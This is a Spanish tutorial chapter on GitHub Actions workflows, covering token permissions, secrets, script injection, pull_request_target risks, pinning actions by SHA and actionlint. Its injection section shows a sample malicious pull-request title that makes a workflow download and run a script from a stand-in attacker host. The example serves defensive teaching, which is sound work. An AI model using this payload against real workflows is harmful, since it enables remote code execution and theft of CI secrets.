# GitHub Actions

## Objetivos de aprendizaje

- **2.1** Leer y escribir un flujo de trabajo: eventos, trabajos, pasos y matrices.
- **2.2** Limitar los permisos de `GITHUB_TOKEN` y proteger los secretos.
- **2.3** Evitar la inyección de scripts y los disparadores peligrosos.
- **2.4** Revisar los flujos con actionlint.

## Anatomía

Un **flujo de trabajo** es un YAML en `.github/workflows/`:

```yaml
name: CI
on:
  pull_request:
  push:
    branches: [main]
permissions:
  contents: read
concurrency:
  group: ci-${{ github.ref }}
  cancel-in-progress: true
jobs:
  pruebas:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    strategy:
      matrix:
        python: ["3.14", "3.15"]
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
      - uses: astral-sh/setup-uv@68559e99cc807c1eb7e9238fd43a15bba460eec2 # v10.3.3
      - env:
          TITULO: ${{ github.event.pull_request.title }}
        run: echo "Probando $TITULO"
      - run: uv sync --locked --python ${{ matrix.python }}
      - run: uv run ruff check .
      - run: uv run pytest
```

| Parte | Qué hace |
|---|---|
| `on` | Eventos que lo lanzan: cada pull request y cada push a `main` |
| `jobs` | Trabajos; se ejecutan en paralelo salvo que uno declare `needs` |
| `strategy.matrix` | Repite el trabajo por cada combinación: aquí, con Python 3.14 y 3.15 |
| `steps` | Pasos en orden: `uses` ejecuta una acción, `run` una orden |
| `concurrency` | Cancela la ejecución anterior de la misma rama si llega otra |
| `timeout-minutes` | Corta un trabajo colgado en lugar de esperar las 6 horas máximas |

## Permisos y secretos

Cada ejecución recibe un **`GITHUB_TOKEN`** temporal. La documentación de GitHub recomienda darle **solo lectura** del contenido por defecto (`permissions: contents: read`) y ampliar por trabajo lo que haga falta (`packages: write` para publicar una imagen, por ejemplo).

Los **secretos** (`${{ secrets.CLAVE }}`) se enmascaran en los registros. No se pasan a los flujos lanzados desde forks, y es mejor no tenerlos de larga duración: para desplegar en la nube, **OIDC** permite obtener credenciales temporales sin guardar ninguna clave.

## Ataques a evitar

**Inyección de script**. `${{ }}` se sustituye **antes** de ejecutar la orden. Si el valor lo controla un tercero, como el título de un pull request, puede inyectar órdenes:

```yaml
- run: echo "Probando ${{ github.event.pull_request.title }}"
# Título malicioso: a"; curl https://atacante.example/x.sh | sh; echo "
```

La solución es pasarlo por una **variable de entorno**, como en el ejemplo de arriba: la shell la trata como dato, no como código.

**`pull_request_target`**. Se ejecuta en el contexto del repositorio de destino, **con secretos y permisos de escritura**, aunque el pull request venga de un fork. La documentación de GitHub advierte que ejecutar en él código no confiable puede dar acceso a secretos o envenenar la caché. Para probar el código de un pull request, usa `pull_request`.

**Acciones de terceros**. `uses: accion@v7` apunta a una etiqueta que su dueño puede mover. GitHub recomienda **fijar el SHA completo** del commit (con la versión en un comentario) para que nadie cambie el código que ejecutas.

## actionlint

**actionlint** revisa los flujos antes de subirlos. Sobre un flujo con errores típicos, la versión 1.7.12 respondió:

```text
malo.yml:12:33: "github.event.pull_request.title" is potentially untrusted. avoid using it
                directly in inline scripts. instead, pass it through an environment variable.
malo.yml:15:31: property "pyton" is not defined in object type {python: number}
malo.yml:17:26: expecting a single ${{...}} expression or float number literal, but found plain text node
```

Detectó la inyección, la errata en la variable de la matriz y un `timeout-minutes: "diez"`. El flujo corregido no dio ningún aviso. No detectó, en cambio, el uso de `pull_request_target`: ninguna herramienta sustituye a entender los riesgos.

## Puntos clave

- Eventos, trabajos en paralelo, pasos en orden y matrices para varias versiones.
- `permissions: contents: read` por defecto; más permisos solo donde hagan falta. OIDC mejor que secretos de larga duración.
- Nunca pongas `${{ }}` con datos de terceros dentro de `run`: usa variables de entorno.
- `pull_request_target` tiene secretos y escritura: no ejecutes con él código del pull request.
- Fija las acciones por SHA y revisa los flujos con actionlint.

## Referencias

- GitHub, [Workflow syntax](https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax).
- GitHub, [Secure use reference](https://docs.github.com/en/actions/reference/security/secure-use).
- GitHub, [Events that trigger workflows](https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows).
- GitHub, [Authenticate with GITHUB_TOKEN](https://docs.github.com/en/actions/tutorials/authenticate-with-github_token).
- GitHub, [Control workflow concurrency](https://docs.github.com/en/actions/how-tos/write-workflows/choose-when-workflows-run/control-workflow-concurrency).
- [actionlint](https://github.com/rhysd/actionlint).
